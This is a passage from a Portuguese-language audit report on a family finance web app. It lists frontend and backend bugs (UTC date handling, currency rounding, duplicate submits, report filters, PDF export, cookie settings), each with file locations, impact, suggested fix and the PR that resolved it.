- **Onde:** `backend:FamiliasController.cs:150-159` (cookie com `SameSite=Strict`, enquanto o `AuthController` usa `None` em produção); `features/familia/familia-api.ts:64` (`selecionarWorkspace` sem `withCredentials`).
- **Problema:** o cookie novo nunca é aceito; a troca só funciona porque o refresh lê a família ativa do banco.
- **Impacto:** cada troca deixa um refresh token órfão válido por 30 dias.
- **Correção:** alinhar `SameSite` e `withCredentials` (ou não emitir cookie nesse endpoint); resolve-se em conjunto com ARQ-01.

#### API-13 — "Resumo financeiro —" sem o nome da pessoa e com todos os valores zerados
**Severidade:** BAIXO · **Status:** Corrigido no PR #522 (o resumo usa `aPagar`/`aReceber` do novo contrato, do ponto de vista da pessoa — "A pessoa deve" quando é pagadora e "A pessoa tem a receber" quando é recebedora, contando as duas direções em contas a pagar e a receber; contas recentes mostram a direção. Antes: PR #516 com título sem travessão quando o nome vem vazio) · **Origem:** telas
- **Onde:** `features/cadastros/PessoaResumoFinanceiroPage.tsx:103` (`Resumo financeiro — {data.nomePessoa}`).
- **Problema:** `nomePessoa` veio vazio da API para pessoa existente; todos os valores vieram R$0,00 embora a pessoa seja pagadora de 10+ contas (pode ser regra de negócio; backend não investigado).
- **Impacto:** tela sem utilidade aparente.
- **Correção:** conferir o contrato de `GET /pessoas/{id}/resumo-financeiro`; no front, omitir o travessão quando o nome for vazio.
- **Evidência:** `b-pessoa-resumo-mobile.png`, `b-pessoa-resumo-desktop.png`.

#### API-14 — Na primeira subida, workers do backend consultam o banco antes das migrations
**Severidade:** BAIXO · **Status:** Corrigido no backend (PR #272 do backend: workers aguardam `EstadoMigracoes`) · **Origem:** telas (correção no backend)
- **Onde:** `backend:ControleFinanceiro.Api/BackgroundServices/AtualizacaoStatusContasWorker.cs:25`; `backend:MigrationStartupService.cs:13-16`.
- **Problema:** em banco novo o log mostra `relation "familias" does not exist` seguido de "Migrations aplicadas com sucesso".
- **Impacto:** só ruído no log do primeiro deploy (o worker tenta de novo no ciclo seguinte).
- **Correção:** workers aguardarem um sinal de "migrations concluídas" ou atraso inicial.

### 3.3 Lógica / bugs

#### BUG-01 — "Hoje" calculado em UTC vira amanhã após 21h (BRT)
**Severidade:** ALTO · **Status:** Corrigido no PR #514 (`todayIso`/`addDaysIso`/`monthRangeIso` em `shared/date.ts` com "hoje" em `America/Sao_Paulo`, aplicados em liquidação, emissão, lançamento rápido, filtros de período, dashboard, agenda, pendências, compras planejadas, conta bancária rápida, nome dos exports, investimentos e mês de referência/intervalo dos relatórios, com teste da virada de mês em UTC) · **Origem:** financeiro (ALTO), ui-base (ALTO), features-b (MÉDIO), features-c (MÉDIO)
- **Onde:** `fin/LiquidarModal.tsx:27-29, 166`; `FAF/useFinancialAccountForm.ts:181`; `fin/module-config.tsx:418, 465`; `fin/FinancialAccountListPage.tsx:95-97, 120-121`; `components/quick-launch/QuickLaunchButton.tsx:67-69` (usado em `:145, :154, :559, :639, :641, :652`); `shared/export/exportListing.ts:70`, `shared/export/richExport.ts:110` (nome de arquivo); `features/dashboard/components/DashboardPendingActions.tsx:17-18`, `DashboardCashPulse.tsx:19`, `DashboardOperationalAgenda.tsx:32`; `features/cadastros/quick-add/QuickAddContaBancariaModal.tsx:14-16`; `features/relatorios/relatorios-helpers.ts:114-123`; `features/investimentos/InvestimentosPage.tsx:70`; `features/compras-planejadas/RealizarCompraPlanejadaPage.tsx:62-64`; `features/agenda/AgendaPage.tsx:232`; `features/compras-planejadas/ComprasPlanejadasListPage.tsx:288, 298`.
- **Problema:** `new Date().toISOString().split('T')[0]` devolve a data UTC; não há helper de "hoje local" em `shared/date.ts`.
- **Impacto:** às 21h30 do dia 30, liquidar grava pagamento no dia 31 (outro mês de competência); compra no cartão na véspera do fechamento pode cair na fatura seguinte; filtro "Hoje", Cash Pulse e Agenda mostram amanhã; em Pendências, conta que vence hoje some da lista mas segue somada em "Total pendente"; saldo inicial de conta rápida nasce com a data de amanhã. Os testes usam a mesma expressão (o de `relatorios-helpers.test.ts:255` só passa em fuso ≤ UTC). `features/compras-planejadas/schemas.ts:24-25` e `features/pendencias/PendingCenterPage.tsx:10-13` já fazem certo.
- **Correção:** `todayLocalIso()` único em `shared/date.ts` (ano/mês/dia locais), substituir todas as ocorrências e testes; montar o range do mês por string, sem `toISOString`.

#### BUG-02 — Propagar alteração de valor para a conta vinculada sempre falha, sem mensagem
**Severidade:** ALTO · **Status:** Corrigido no PR #514 (paliativo) e no PR #522 (a propagação passa a ser feita pelo backend numa única chamada com `propagarParaVinculada: true`, que redistribui os rateios da vinculada; o diálogo pergunta antes de salvar e, se a API recusar, nada é salvo) · **Origem:** financeiro
- **Onde:** `FAF/useFinancialAccountForm.ts:547-564`; `FAF/SummarySidebar.tsx:777`; `backend:Common/Validation/ContaPagarValidator.cs:70-79`.
- **Problema:** `mergedValues` mistura rateios antigos da vinculada com valores novos; a soma deixa de fechar e o validator rejeita. `try/finally` sem `catch`.
- **Impacto:** conta de R$ 100 com reembolso vinculado editada para R$ 120 → "Sim, propagar" → 400, diálogo continua aberto, origem com 120 e vinculada com 100.
- **Correção:** curto prazo — com 1 rateio, ajustar `rateios[0].valor` para o novo líquido e adicionar `catch` com `getApiErrorMessage`; melhor — endpoint único transacional (ARQ-02).

#### BUG-03 — Título vencido (ou parcial) não pode ser cancelado pela interface
**Severidade:** ALTO · **Status:** Corrigido no PR #502 (`VENCIDA` incluída; `PARCIAL` segue sem "Cancelar Título" — decisão de produto pendente) · **Origem:** financeiro
- **Onde:** `FAF/SummarySidebar.tsx:650`; `fin/FinancialAccountListPage.tsx:470-500`; domínio permite: `backend:Domain/Financeiro/ContaPagar.cs:607-615` (só bloqueia LIQUIDADA).
- **Problema:** "Cancelar Título" só aparece para `PENDENTE | FUTURO | EM_FATURA`; o job move PENDENTE→VENCIDA e o botão some.
- **Impacto:** boleto lançado errado que venceu ontem não pode ser cancelado; a saída é liquidar/estornar ou mexer na data.
- **Correção:** incluir `VENCIDA` (e decidir sobre `PARCIAL`) na condição; idem no diálogo de parcelas.

#### BUG-04 — Importação de fatura: página e modal são cópias que já divergiram
**Severidade:** ALTO · **Status:** Corrigido no PR #505 (página e modal usam o hook `useImportarFatura`: mesmo payload com vencimento da fatura e parcela, mesma regra de pular a IA, aviso quando a carga inicial falha; teste da página adicionado) · **Origem:** financeiro
- **Onde:** `fin/ImportarFaturaPage.tsx` (469 linhas; rota `faturas/importar`; menu em `layouts/NeonLedgerLayout.tsx:31`) × `fin/ImportarFaturaModal.tsx` (491 linhas). Página `:166-172` não envia `dataVencimentoFatura`, `numeroParcela`, `quantidadeParcelas` (modal `:185-194` envia); página chama a IA sempre (`:126-127`), modal pula (`:148`); página sem `.catch` na carga inicial (`:64-75`) e sem teste.
- **Impacto:** o mesmo PDF importado pelo menu cria lançamentos sem a fatura/parcela que o parser identificou; pelo botão da lista sai certo.
- **Correção:** extrair `useImportarFatura` + `<ImportarFaturaContent>` para os dois invólucros, ou apagar a página e apontar a rota para a lista com o modal aberto.

#### BUG-05 — "Editar" compra planejada abre formulário de criação vazio e cria duplicata
**Severidade:** ALTO · **Status:** Corrigido no PR #505 (a rota `:id` carrega a compra, salva com `atualizar` e aceita a data já salva; compra já realizada não abre para edição. Cancelar pela UI passa a ser possível pelo campo Status da edição; não há ação de excluir. No PR #510, a edição lista as fotos já salvas — `GET /anexos/compras-planejadas/{id}` — com tamanho e botão "Baixar"; falha nessa consulta não bloqueia a edição) · **Origem:** features-c
- **Onde:** `routes/route-definitions.tsx:165-166` (`:id` → `NovaCompraPlanejadaPage`); `features/compras-planejadas/NovaCompraPlanejadaPage.tsx:177` (sempre `criar`); `features/compras-planejadas/ComprasPlanejadasListPage.tsx:226-230`; `services/http/compras-planejadas-api.ts:38` (`atualizar` sem chamadas).
- **Problema:** a página não lê o id da rota.
- **Impacto:** "Editar" na compra "Geladeira R$ 4.000" mostra formulário em branco; confirmar cria uma segunda compra e a original fica inalterada. Também não há como cancelar/excluir uma compra planejada pela UI.
- **Correção:** na rota `:id`, carregar `obterPorId`, `reset` no form, `atualizar` no submit, ajustar rótulos; teste do fluxo de edição.

#### BUG-06 — Planos: "Adiantar parcela" e "Cancelar" sem tratamento de erro; adiantar gera lançamento com um clique
**Severidade:** ALTO · **Status:** Corrigido no PR #505 ("Adiantar parcela" e "Cancelar" abrem `ConfirmDialog` — o de adiantar mostra valor e conta — e notificam sucesso e erro da API) · **Origem:** features-c
- **Onde:** `features/planos/PlanosPage.tsx:415-423, 535, 537`.
- **Problema:** as mutations não têm `onError` nem feedback; o interceptor global só notifica 5xx/rede, então 4xx falha em silêncio. "Adiantar" movimenta dinheiro sem confirmação; "Cancelar" usa `confirm()` nativo.
- **Impacto:** toque acidental cria parcela e conta a pagar sem desfazer; recusa 422 não mostra nada e o usuário toca de novo.
- **Correção:** `onError` com `getApiErrorMessage`, `notify('success')` e confirmação inline (padrão de `ApiKeysPage`) mostrando valor e conta.

#### BUG-07 — Falha de rede durante o refresh desloga o usuário
**Severidade:** ALTO · **Status:** Corrigido no PR #502 (sessão só é encerrada com 401/403 do refresh; rede/timeout/5xx mantêm a sessão — o interceptor rejeita com aviso e o `ProtectedRoute` mostra "Sem conexão com o servidor" + "Tentar novamente") · **Origem:** core
- **Onde:** `services/http/api-client.ts:48` (`.catch(() => null)`), `:101-108`; `routes/ProtectedRoute.tsx:51-55`.
- **Problema:** não há distinção entre refresh recusado (401) e refresh que não respondeu (timeout de 10 s, offline, 5xx, cold start).
- **Impacto:** PWA aberto com sinal ruim → `clearSession()` e redirecionamento ao login, embora o cookie seja válido.
- **Correção:** limpar sessão só com 401/403 do refresh; em erro de rede/5xx, estado "sem conexão" com "Tentar novamente" e, no interceptor, rejeitar o erro original sem `clearSession`.

#### BUG-08 — Exportação PDF: janela pré-aberta com `noopener` é sempre `null` e o auto-print conflita com a CSP
**Severidade:** ALTO · **Status:** Corrigido no PR #505 (sem `window.open`: relatório em `<iframe>` oculto com `srcdoc` e `print()` chamado pela aplicação; script inline removido do HTML; `printDashboard` passa a imprimir. Não testado em Chrome, Safari iOS nem PWA instalado) · **Origem:** ui-base (ALTO), core (MÉDIO)
- **Onde:** `components/data/ExportButton.tsx:63, 74`; `fin/FaturaDetailPage.tsx:229`; `shared/export/printReportShared.ts:100-119`; `shared/export/printReport.ts:125`; `shared/export/printReportMobile.ts:139`; `shared/export/printDashboard.ts:276`; `security/content-security-policy.ts:9`.
- **Problema:** (a) `window.open(url, target, 'noopener')` retorna `null` por especificação: a aba `about:blank` fica em branco para sempre e uma segunda aba é aberta fora do gesto do usuário (sujeita a bloqueio de popup); (b) o HTML depende de `<script>…window.print()</script>` inline, e documentos `blob:`/`about:blank` herdam a CSP `script-src 'self'` (não verificado em runtime; em dev funciona porque a CSP de dev tem `'unsafe-inline'`); (c) `printDashboard` nem tem o script.
- **Impacto:** "PDF" abre aba vazia, o relatório aparece em outra aba (ou é bloqueado) e o diálogo de impressão não abre. Os testes mascaram (`ExportButton.test.tsx:46-57` mocka `window.open`).
- **Correção:** `<iframe>` oculto same-origin + `contentWindow.print()` (ou `window.open('', '_blank')` sem `noopener`, `win.opener = null`, `win.print()` a partir do código da aplicação); fechar `win` no `catch`; testar em Chrome, Safari iOS e PWA instalado.

#### BUG-09 — Cabeçalhos "ordenáveis" que não ordenam em 5 tabelas; `sorter` por função é ignorado
**Severidade:** ALTO · **Status:** Corrigido no PR #502 (sem `onTableChange` a tabela ordena as próprias linhas: `sorter` em função ou valor do `dataIndex`, números e datas pelo valor, vazios no fim; colunas sem `dataIndex` nem função deixam de ser clicáveis; `aria-sort` adicionado no PR #505) · **Origem:** ui-base
- **Onde:** `components/data/AppDataTable.tsx:87-90, 446-465`; consumidores sem `onTableChange`: `features/cadastros/PessoaResumoFinanceiroPage.tsx`, `features/conciliacao/ConciliacaoListPage.tsx`, `features/conciliacao/ConciliacaoDetailPage.tsx`, `features/dashboard/components/DashboardTransactionList.tsx`, `features/importacoes-whatsapp/ImportacaoWhatsappDetailPage.tsx` (`sorter` por função em `:800, :814`, nunca chamado).
- **Problema:** toda coluna é ordenável por padrão, mas não existe ordenação client-side; o clique só alterna o ícone.
- **Impacto:** o usuário conclui que a ordenação está quebrada; diverge de `/docs/SHARED_TABLE_STANDARD_2026_10_15.md`.
- **Correção:** ordenável só com `sorter === true` (server, exige `onTableChange`) ou função (client, ordenar cópia em `useMemo`); default não ordenável; `aria-sort` no `<th>`; revisar as 8 listas server-side, que passarão a precisar de `sorter: true`.

#### BUG-10 — DRE e Análises herdam o filtro "Tipo" da aba Contas gerenciais
**Severidade:** ALTO · **Status:** Corrigido no PR #502 (a DRE consulta sempre sem `tipo`; Análises exibe o próprio filtro "Tipo" e continua a usá-lo) · **Origem:** features-b
- **Onde:** `features/relatorios/use-report-data.ts:56-60`; `features/relatorios/report-data.ts:6`; `features/relatorios/RelatoriosPage.tsx:53, 456, 998-1063`.
- **Problema:** `contaTipo` é estado único na URL; a DRE usa a mesma consulta mas não exibe nem limpa o filtro.
- **Impacto:** com Tipo = Despesas, a DRE mostra "Nenhuma receita no período" e resultado negativo; o Excel sai igual; nada indica o filtro ativo.
- **Correção:** DRE sempre consulta sem `tipo` (fonte própria ou filtro client-side só nas abas donas).

#### BUG-11 — Abas Cartões e Alertas usam fontes filtradas por outra aba
**Severidade:** ALTO · **Status:** Corrigido no PR #513 (faturas, recorrências e fluxo só recebem os filtros quando a aba dona está ativa; alerta de fluxo cita o horizonte consultado) · **Origem:** features-b
- **Onde:** `features/relatorios/report-data.ts:11, 15`; `features/relatorios/use-report-data.ts:93-101, 102-112`; `features/relatorios/RelatoriosPage.tsx:256-272, 660-662`; `features/relatorios/relatorios-helpers.ts:55-64, 90-101`.
- **Problema:** "Fatura do mês" vem da consulta com `faturaStatus`/`faturaSearch` da aba Faturas; alertas usam recorrências com filtros da aba Recorrências e o fluxo com `fluxoDias` da aba Fluxo.
- **Impacto:** Faturas com Status = Pagas → Cartões soma só pagas e mostra "Sem fatura no mês"; Recorrências = Pausadas → some o alerta de ativas; com Horizonte 90 dias o alerta segue dizendo "próximos 30 dias" (`relatorios-helpers.ts:61`).
- **Correção:** fontes próprias sem filtro de aba para `cartoes` e `alertas` (ou zerar filtros na chave quando a aba ativa não é a dona).

#### BUG-12 — Contas a receber: dois campos "Pagador" obrigatórios, um deles ignorado
**Severidade:** MÉDIO · **Status:** Corrigido no PR #510 (mesmo mapeamento do lançamento rápido: o campo principal do formulário de contas a receber vira "Recebedor" e vai em `recebedorId`; os chips são os pagadores — `pagadorId` e `pagadoresAdicionaisIds`, lista de pessoas pagadoras; a edição carrega `recebedorId`/`pagadorId` do detalhe; duplicidade conferida pelo pagador. Listagem, filtro e exportação continuam rotulados "Pagador". Dados já gravados com `recebedorId` vazio não foram corrigidos) · **Origem:** financeiro, telas (rótulo repetido)
- **Onde:** `FAF/GeneralInfoSection.tsx:199-224, 267-269`; `FAF/ResponsaveisChipsSection.tsx:16-17, 78`; `fin/schemas.ts:13-14`; `fin/module-config.tsx:453-460, 466, 742-743`; `backend:ContaReceberCriacaoService.cs:35-37`.
- **Problema:** com 1 chip, `responsavelId` não entra no payload (vale `pessoaId`); com 2+ chips o backend cria uma conta por id de `pagadoresAdicionaisIds` e `pessoaId` deixa de valer. `toFormValues` preenche os dois com o mesmo `pagadorId`. O `RecebedorId` do contrato nunca é enviado, embora a lista tenha coluna e filtro "Recebedor".
- **Impacto:** João no combo e Maria no chip → salva João; João no combo e Maria+Pedro nos chips → contas para Maria e Pedro, nenhuma para João.
- **Correção:** em receber, esconder o ComboBox `pessoaId` e derivar `pagadorId` do primeiro chip (ou o inverso) e usar o segundo campo para `recebedorId`. Ver API-03 e a contradição C-01.
- **Evidência:** `a-contas-receber-novo-desktop.png`.

#### BUG-13 — Centavos perdidos/sobrando na divisão por membro; valores customizados não validados
**Severidade:** MÉDIO · **Status:** Corrigido no PR #514 (divisão em centavos com resto na última parte; ✓ só com soma exata e aviso de excesso; `CurrencyInput` por membro; valores descartados quando o líquido muda; `superRefine` valida a soma enviada) · **Origem:** financeiro
- **Onde:** `FAF/ResponsaveisChipsSection.tsx:38-49, 73-74, 172-207`; `fin/schemas.ts:40`.
- **Problema:** (a) o resto é dividido e arredondado sem centavo residual (100 com primeiro = 33,33 → soma 100,01); (b) tolerância de "✓" é 0,02; (c) se o líquido muda, `responsaveisValores` fica velho e o schema não valida a soma; (d) `ValorInput` transforma "10.50" em R$ 1.050,00.
- **Impacto:** contas por membro somando 1 centavo a mais/menos, ou valores 100× maiores.
- **Correção:** calcular em centavos inteiros com resto na última parte; validar soma no `superRefine`; limpar `responsaveisValores` quando o líquido muda; usar `shared/CurrencyInput`.

#### BUG-14 — Valores monetários enviados sem arredondar (float)
**Severidade:** MÉDIO · **Status:** Corrigido no PR #514 (`roundCurrency`/`toCentavos` em `shared/currency.ts`; total de "parcela × quantidade" arredondado; liquidação compara em centavos, sem buraco em R$ 0,01) · **Origem:** financeiro
- **Onde:** `FAF/TermsValueSection.tsx:67, 77-80`; `fin/LiquidarModal.tsx:48, 86, 90-92, 121`; `fin/module-config.tsx:275` (`roundCurrency`).
- **Problema:** `valorOriginal = parcela * qtd` vai cru (16,67 × 6 = 100.02000000000001); `valorRestante` e a soma das linhas também; os limiares `isIgual/isMaior/isMenor` deixam um buraco em diferença de exatamente 0,01 (passo "opções" sem opção).
- **Impacto:** na criação o backend arredonda; na liquidação o arredondamento não foi verificado — risco de ficar PARCIAL com fração de centavo.
- **Correção:** exportar `roundCurrency` (ou mover para `shared/currency`) e aplicar em todo valor calculado; comparar em centavos.

#### BUG-15 — Preset "Personalizado" do período nunca mostra os campos de data
**Severidade:** MÉDIO · **Status:** Corrigido no PR #514 (`periodoPreset` guardado nos filtros, fora da query; presets relativos recalculados a partir de hoje ao consultar, inclusive vindos do `sessionStorage`/visões salvas; lógica em `fin/period-presets.ts`) · **Origem:** financeiro
- **Onde:** `fin/FinancialAccountListPage.tsx:150-159, 769-777, 789`; teste que não percebe: `fin/FinancialAccountListPage.period.test.tsx:286-312`.
- **Problema:** "Personalizado" grava `dataInicial = dataFinal = hoje`; o select é controlado por `detectPeriodPreset`, que reconhece isso como "hoje".
- **Impacto:** partindo de qualquer preset, o usuário nunca chega aos dois campos de data.
- **Correção:** guardar o preset escolhido no estado dos filtros (`periodoPreset`) em vez de inferi-lo; resolve também presets relativos congelados em datas absolutas no `sessionStorage`/visões salvas.

#### BUG-16 — Links para rotas inexistentes e página órfã
**Severidade:** MÉDIO · **Status:** Corrigido no PR #513 (rotas `/recorrencias/:id`, `/pessoas/:id` e `/agente/chat`; ação "Resumo financeiro" em pessoas; "Campos alterados" mostra o valor anterior) · **Origem:** financeiro (MÉDIO), features-b (BAIXO)
- **Onde:** `FAF/HistoricoSection.tsx:65` (`/regras-recorrencia/:id`; a rota é `recorrencias/:id`, `routes/route-definitions.tsx:285`); `features/cadastros/PessoaResumoFinanceiroPage.tsx:97` (`/cadastros/pessoas/${id}`; a rota é `pessoas/:id`, `routes/route-definitions.tsx:51`); `features/dashboard/components/DashboardAiInsights.tsx:87` (`/agente`; só existem `agente/chat` e `agente/whatsapp`, `routes/router.tsx:121-126`).
- **Problema:** os três caem em página não encontrada. Nenhum lugar do app navega para `pessoas/:id/resumo-financeiro`. No histórico, `AlteracaoRow` (`FAF/HistoricoSection.tsx:23-33`) recebe `antes` e não exibe.
- **Impacto:** cliques que levam ao 404; página de resumo sem entrada.
- **Correção:** corrigir os `to`; adicionar ação "Resumo financeiro" em `pessoasModuleConfig.rowActions` ou remover página/rota/endpoint; exibir o valor anterior em "Campos alterados".

#### BUG-17 — Detalhe da fatura: coluna "Pagador" sempre vazia, total do PDF soma estornos e status cru
**Severidade:** MÉDIO · **Status:** Corrigido no PR #513 (a API manda estorno com valor negativo: o XLSX é que contava o estorno como débito; a regra de sinal agora é a mesma em XLSX, PDF e PDF mobile) · **Origem:** financeiro
- **Onde:** `fin/FaturaDetailPage.tsx:496-502` (`dataIndex: 'responsavelNome'`; `FaturaItemResponse` só tem `pagadorNome`, `types/generated/api.ts:1836-1852`); `:211` × `:201`; `:531`.
- **Problema:** coluna mostra "—" em todos os itens e ordenar manda `sortBy=responsavelNome`; o total do PDF soma estorno como compra (o XLSX usa o sinal certo); status aparece como "EM_FATURA".
- **Impacto:** PDF diverge do "Total da fatura" do cabeçalho.
- **Correção:** `dataIndex/key: 'pagadorNome'`; mesmo sinal do `signedValue` no `totalValue`; rótulo para o status.

#### BUG-18 — Fluxo de cancelamento faz só uma pergunta quando a conta tem mais de uma característica
**Severidade:** MÉDIO · **Status:** Corrigido no PR #514 (as perguntas aplicáveis — compra planejada, recorrência, parcelas — são feitas em sequência e enviadas juntas num único cancelamento; recorrência lida do estado salvo, não do toggle) · **Origem:** financeiro
- **Onde:** `FAF/SummarySidebar.tsx:440-460, 466`; `fin/module-config.tsx:655`.
- **Problema:** cadeia de `if … return` (compra planejada → recorrência → parcelas); `hasRecorrenciaOrigin` usa o toggle do form, não o estado salvo.
- **Impacto:** compra planejada parcelada só pergunta sobre o planejamento (`cancelarParcelasFuturas` nunca é oferecido); ligar "recorrente" sem salvar e cancelar pergunta sobre pausar recorrência inexistente.
- **Correção:** um único diálogo acumulando as perguntas aplicáveis, com dados do detalhe carregado.

#### BUG-19 — Duplo envio possível e ações sem feedback no formulário de conta
**Severidade:** MÉDIO · **Status:** Corrigido no PR #514 (`saving` do hook com guarda por ref em submit, "Criar mesmo assim", "Incluir na próxima fatura", "Apenas esta", "Esta e as futuras" e propagar; os modais ficam abertos com loading até terminar; "Cancelar Título"/"Estornar Pagamento" usam `actionLoading`) · **Origem:** financeiro
- **Onde:** `FAF/useFinancialAccountForm.ts:388-394, 417-432, 439-457`; `FAF/SummarySidebar.tsx:492, 504, 650-666, 686-703, 780-791`; `fin/FinancialAccountFormPage.tsx:171, 179`.
- **Problema:** `isSubmitting` do RHF só cobre o `handleSubmit`; "Criar mesmo assim", "Incluir na próxima fatura", "Apenas esta", "Esta e as futuras" rodam fora dele; "Cancelar Título" e "Estornar Pagamento" não usam `actionLoading`.
- **Impacto:** em rede lenta, tocar "Confirmar" de novo cria dois lançamentos.
- **Correção:** um `saving` próprio do hook, ligado em todos os caminhos de escrita, usado em `submitDisabled` e nos modais.

#### BUG-20 — Resumos e totais calculados só com a página atual
**Severidade:** MÉDIO · **Status:** Corrigido no PR #522 (Movimentações usa `summary.porContaBancaria` no cabeçalho de cada conta; "Saldo nesta página" fica só como fallback se o resumo não trouxer a conta). Antes: PR #513 (Investimentos, Planos, Agenda, Faturas) e PR #517 (Recorrências) · **Origem:** financeiro, features-c
- **Onde:** `fin/RecurrenceListPage.tsx:83-99, 153-156` (`summary.valorTotal` da API não é usado; pausadas/encerradas entram na soma "mensal"); `fin/MovimentacoesPage.tsx:182-204` ("Saldo" por conta soma só os 50 visíveis); `fin/FaturasPage.tsx:168-172`; `features/investimentos/InvestimentosPage.tsx:423-429, 526-528` (pageSize 50, sem paginação); `features/planos/PlanosPage.tsx:400-405, 426-428`; `features/agenda/AgendaPage.tsx:127, 133` (pageSize 300).
- **Problema:** cards somam os itens recebidos; `totalItems` é ignorado.
- **Impacto:** com 30 recorrências os cards mostram o total de 20 e mudam ao trocar de página; o 51º investimento não aparece nem entra no total.
- **Correção:** totais no `summary` do backend (como `summary.valorTotalEstimado` em compras planejadas) ou rótulo "nesta página"/"mostrando N de M".

#### BUG-21 — Chips de pagador (receber): pessoa criada pelo "Nova pessoa" aparece como UUID
**Severidade:** MÉDIO · **Status:** Corrigido no PR #510 (junto com BUG-12: os chips leem sempre a lista recarregada por `reloadResponsavelOptions` e o quick-add abre com `defaultRole="pagador"` em contas a receber) · **Origem:** financeiro
- **Onde:** `FAF/ResponsaveisChipsSection.tsx:17, 62-71, 162-167`.
- **Problema:** em `personRole='pagador'` os chips leem `pessoaOptions`, mas o quick-add recarrega só `reloadResponsavelOptions` e abre com `defaultRole="membro"`.
- **Impacto:** chip mostra o id em vez do nome.
- **Correção:** `reloadPessoaOptions` e `defaultRole="pagador"` quando `isPagador`.

#### BUG-22 — Colunas "Responsável"/"Pessoa" trocadas em Lançamentos e Recorrências (relatórios)
**Severidade:** MÉDIO · **Status:** Corrigido no PR #513 (receber → `recebedorNome`; Recorrências por `pessoaSecundariaNome`. O filtro segue por nome: a API não devolve o id da pessoa secundária) · **Origem:** features-b
- **Onde:** `features/relatorios/RelatoriosPage.tsx:164-170, 195-196, 837`; `features/relatorios/relatorios-helpers.ts:347, 494-495`; `types/generated/api.ts:1135` (`recebedorNome`).
- **Problema:** em receber, tela e Excel repetem o pagador nas duas colunas; em Recorrências a tela mostra `pessoaNome` em "Responsável", o Excel usa `pessoaSecundariaNome` e o filtro compara por nome contra a contraparte.
- **Impacto:** conta de "Cliente A" para "Maria" aparece com Responsável = Cliente A; filtrar por "Maria" só acha contrapartes chamadas Maria. O teste `RelatoriosPage.test.tsx:922-939` descreve campo que o código não usa.
- **Correção:** receber → `responsavelNome: r.recebedorNome`; recorrências → coluna e filtro por `pessoaSecundariaNome` (idealmente por id no backend).

#### BUG-23 — Excel dos relatórios não corresponde ao que está na tela
**Severidade:** MÉDIO · **Status:** Corrigido no PR #513 (export recebe as listas filtradas e os filtros ativos; planilha própria para Análises; Comparativo grava o período consultado) · **Origem:** features-b
- **Onde:** `features/relatorios/RelatoriosPage.tsx:140-157, 164-170, 274-276`; `features/relatorios/relatorios-helpers.ts:186-563` (`:191`); `features/relatorios/use-report-data.ts:125`.
- **Problema:** (a) o export ignora filtros client-side (cartão, busca, responsável); (b) "Análises" cai no default e baixa `relatorio-geral-<mês>.xlsx`; (c) a planilha registra só "Mês de referência"; (d) "Comparativo" grava um mês que a consulta não usa.
- **Impacto:** filtrar Faturas por um cartão e exportar traz todos os cartões.
- **Correção:** passar as listas já filtradas e os filtros ativos ao export; ramo próprio para `analises` (ou esconder o botão).

#### BUG-24 — Lançamentos (relatório): parcelamentos colapsados em uma linha com valor de uma parcela
**Severidade:** MÉDIO · **Status:** Corrigido no PR #513 (uma linha por parcela, exibida como "n/N"; tela e Excel usam `buildLancamentosRows`) · **Origem:** features-b
- **Onde:** `features/relatorios/RelatoriosPage.tsx:205-211, 744, 792`; `features/relatorios/relatorios-helpers.ts:461-502`.
- **Problema:** parcelas do mesmo `grupoParcelamentoId` viram uma linha com "10x" e o valor/vencimento/status de uma só; os cards usam totais do servidor.
- **Impacto:** soma das linhas ≠ "Total a pagar"; "Lançamentos: 10" com 1 linha; deduplicação diferente entre tela e Excel.
- **Correção:** ao agrupar, somar o valor do grupo e mostrar "10x de R$100" (ou não agrupar e exibir "3/10").

#### BUG-25 — Quick-add de Conta gerencial mantém a conta pai ao trocar a natureza
**Severidade:** MÉDIO · **Status:** Corrigido no PR #514 (conta pai e opções limpas ao trocar a natureza; erro do cadastro rápido mostra a mensagem da API) · **Origem:** features-b
- **Onde:** `features/cadastros/quick-add/QuickAddContaGerencialModal.tsx:29-35, 58-59, 97, 104-108`.
- **Problema:** trocar "Natureza" recarrega as opções mas não limpa `contaPaiId`.
- **Impacto:** filho Receita sob pai Despesa; se o backend rejeitar, só "Falha ao salvar"; se aceitar, hierarquia inconsistente (validação do backend não verificada).
- **Correção:** `setContaPaiId('')` ao mudar o tipo.

#### BUG-26 — `ehCartao` diverge entre o formulário e o quick-add de Forma de pagamento
**Severidade:** MÉDIO · **Status:** Corrigido (PR #514: regra única `isCartaoTipo` no formulário e no cadastro rápido, sem toggle livre. PR #517: Débito continua cartão por decisão do dono do produto, documentado em `features/cadastros/forma-pagamento.ts`) · **Origem:** features-b
- **Onde:** `features/cadastros/module-config.tsx:424-431` (derivado de `tipo`); `features/cadastros/quick-add/QuickAddFormaPagamentoModal.tsx:27, 43, 93` (toggle livre).
- **Problema:** duas regras para o mesmo campo.
- **Impacto:** quick-add cria "Pix" com `ehCartao = true` ou "Crédito" com `false`; o formulário completo recalcula em silêncio; Débito vira "cartão que gera fatura".
- **Correção:** função única `isCartao(tipo)` (decidir se Débito entra) nos dois lugares e remover o toggle; depende da regra de fatura no backend.

#### BUG-27 — Ações de linha dos cadastros sem tratamento de erro nem confirmação
**Severidade:** MÉDIO · **Status:** Corrigido no PR #514 (erro das ações de linha vira toast com a mensagem da API; "Inativar" pede confirmação em pessoas, formas de pagamento, contas bancárias, cartões e contas gerenciais) · **Origem:** features-b
- **Onde:** `features/cadastros/MasterDataListPage.tsx:133-136`; `features/cadastros/module-config.tsx:362-369` (e equivalentes).
- **Problema:** `await action.onClick?.(record)` sem `try/catch`; inativar é um clique.
- **Impacto:** inativar conta bancária/cartão em uso com 4xx → rejeição não tratada, nenhuma mensagem.
- **Correção:** `try/catch` com toast da mensagem da API e confirmação para inativar.

#### BUG-28 — Datas puras exibidas um dia antes na tabela de Investimentos
**Severidade:** MÉDIO · **Status:** Corrigido no PR #513 · **Origem:** features-c
- **Onde:** `features/investimentos/InvestimentosPage.tsx:31-33, 660, 665` (`new Date('2026-01-15').toLocaleDateString`; contrato `DateOnly`, `backend:InvestimentosContracts.cs:11`).
- **Problema:** data pura ISO é interpretada como UTC e formatada em horário local.
- **Impacto:** aplicação em 15/01 aparece como 14/01 na tabela, enquanto o export (que usa `formatDateBR`) mostra 15/01.
- **Correção:** usar `formatDateBR` na tabela (ver também CC-04 sobre `formatDateBR` com datetime).

#### BUG-29 — Realizar compra: parcelas desejadas do planejamento são sempre zeradas para 1
**Severidade:** MÉDIO · **Status:** Corrigido no PR #513 · **Origem:** features-c
- **Onde:** `features/compras-planejadas/RealizarCompraPlanejadaPage.tsx:306` vs. `:243-244`.
